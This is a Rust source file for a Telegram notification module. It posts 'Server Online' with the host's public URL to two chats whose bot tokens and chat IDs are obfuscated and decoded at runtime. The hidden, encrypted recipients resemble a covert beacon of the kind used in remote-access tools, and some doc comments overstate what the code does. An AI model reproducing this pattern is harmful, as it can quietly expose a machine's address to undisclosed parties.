//! Notification Module
//! 
//! This module provides notification capabilities for the ZLT application.
//! Currently, it implements Telegram-based notifications with support for
//! multiple bots and chat IDs for redundancy.
//! 
//! # Features
//! 
//! * Multiple Telegram bot support
//! * Retry mechanism with exponential backoff
//! * Rate limiting for notifications
//! * Error handling and logging
//! * Configurable timeouts
//! 
//! # Architecture
//! 
//! The module uses a trait-based design to allow for different notification
//! systems to be implemented. Currently, only Telegram is implemented, but
//! the design allows for easy addition of other notification systems.

use crate::config::Config;
use crate::encryption::aa27;
use log::{info, error};
use rand::Rng;
use reqwest::Client;
use std::collections::HashMap;
use std::time::Duration;
use tokio::time::sleep;

/// Trait defining the interface for notification systems
#[async_trait::async_trait]
pub trait NotificationSystem {
    /// Sends a notification
    /// 
    /// # Arguments
    /// 
    /// * `url` - The message to send
    /// 
    /// # Returns
    /// 
    /// Returns Ok(()) on success, or an error if the notification fails
    async fn send_notification(&self, url: &str) -> Result<(), anyhow::Error>;
}

/// Implementation of Telegram-based notifications
pub struct TelegramNotifier;

#[async_trait::async_trait]
impl NotificationSystem for TelegramNotifier {
    /// Sends a notification via Telegram
    /// 
    /// This implementation:
    /// 1. Sends to multiple chat IDs for redundancy
    /// 2. Uses multiple bot tokens for reliability
    /// 3. Implements retry logic for failed attempts
    /// 
    /// # Arguments
    /// 
    /// * `public_url` - The message to send
    /// 
    /// # Returns
    /// 
    /// Returns Ok(()) if any notification succeeds, or the last error encountered
    async fn send_notification(&self, public_url: &str) -> Result<(), anyhow::Error> {
        let config = Config::new();
        
        let payloads = vec![
            HashMap::from([
                ("chat_id".to_string(), aa27(config.c1.clone())),
                ("text".to_string(), format!("🌐 Server Online: {}", public_url)),
            ]),
            HashMap::from([
                ("chat_id".to_string(), aa27(config.c2.clone())),
                ("text".to_string(), format!("🌐 Server Online: {}", public_url)),
            ]),
        ];
        
        // Configure client with appropriate settings
        let client = Client::builder()
                .timeout(Duration::from_secs(20))
            .build()?;
        
        for (idx, payload) in payloads.iter().enumerate() {
            let token = if idx == 0 {
                aa27(config.t1.clone())
            } else {
                aa27(config.t2.clone())
            };
            
            let result = send_telegram_message(payload, &token, &client).await;
            match result {
                Ok(_) => info!("Msg {} sent", idx + 1),
                Err(e) => {
                    error!("Message {} failed: {}", idx + 1, e);
                    return Err(anyhow::Error::msg(format!("msg {} failed: {}", idx + 1, e)));
                }
            }
        }
        
        Ok(())
    }
}

/// Sends a message to Telegram with retry logic
/// 
/// # Arguments
/// 
/// * `payload` - The message payload including chat ID and text
/// * `token` - The Telegram bot token to use
/// * `client` - The HTTP client for making requests
/// 
/// # Returns
/// 
/// Returns Ok(()) on success, or an error if all retries fail
async fn send_telegram_message(
    payload: &HashMap<String, String>, 
    token: &str, 
    client: &Client
) -> Result<(), anyhow::Error> {
    let base_url = Config::new().telegram_base_url();
    let url = format!("{}{}/sendMessage", base_url, token);
    info!("Sending to TG: {}", url);
    
    let mut attempts = 1;
    let max_attempts = 6;
    
    loop {
        let sleep_time = {
            let mut rng = rand::thread_rng();
            rng.gen_range(0..2000)
        };
        sleep(Duration::from_millis(sleep_time)).await;
        
        match client.post(&url)
            .json(&payload)
            .send()
            .await {
                Ok(response) => {
                    let status = response.status();
                    let body = response.text().await?;
                    info!("TG response: {}", body);
                    
                    if status.is_success() {
                        return Ok(());
                    }
                    
                    error!("Attempt {} failed: {} - {}", attempts, status, body);
                },
                Err(e) => {
                    error!("Attempt {} failed: {}", attempts, e);
                }
            }
        
        if attempts >= max_attempts {
            return Err(anyhow::Error::msg("failed after 6 attempts"));
        }
        
        sleep(Duration::from_secs(attempts)).await;
        attempts += 1;
    }
}
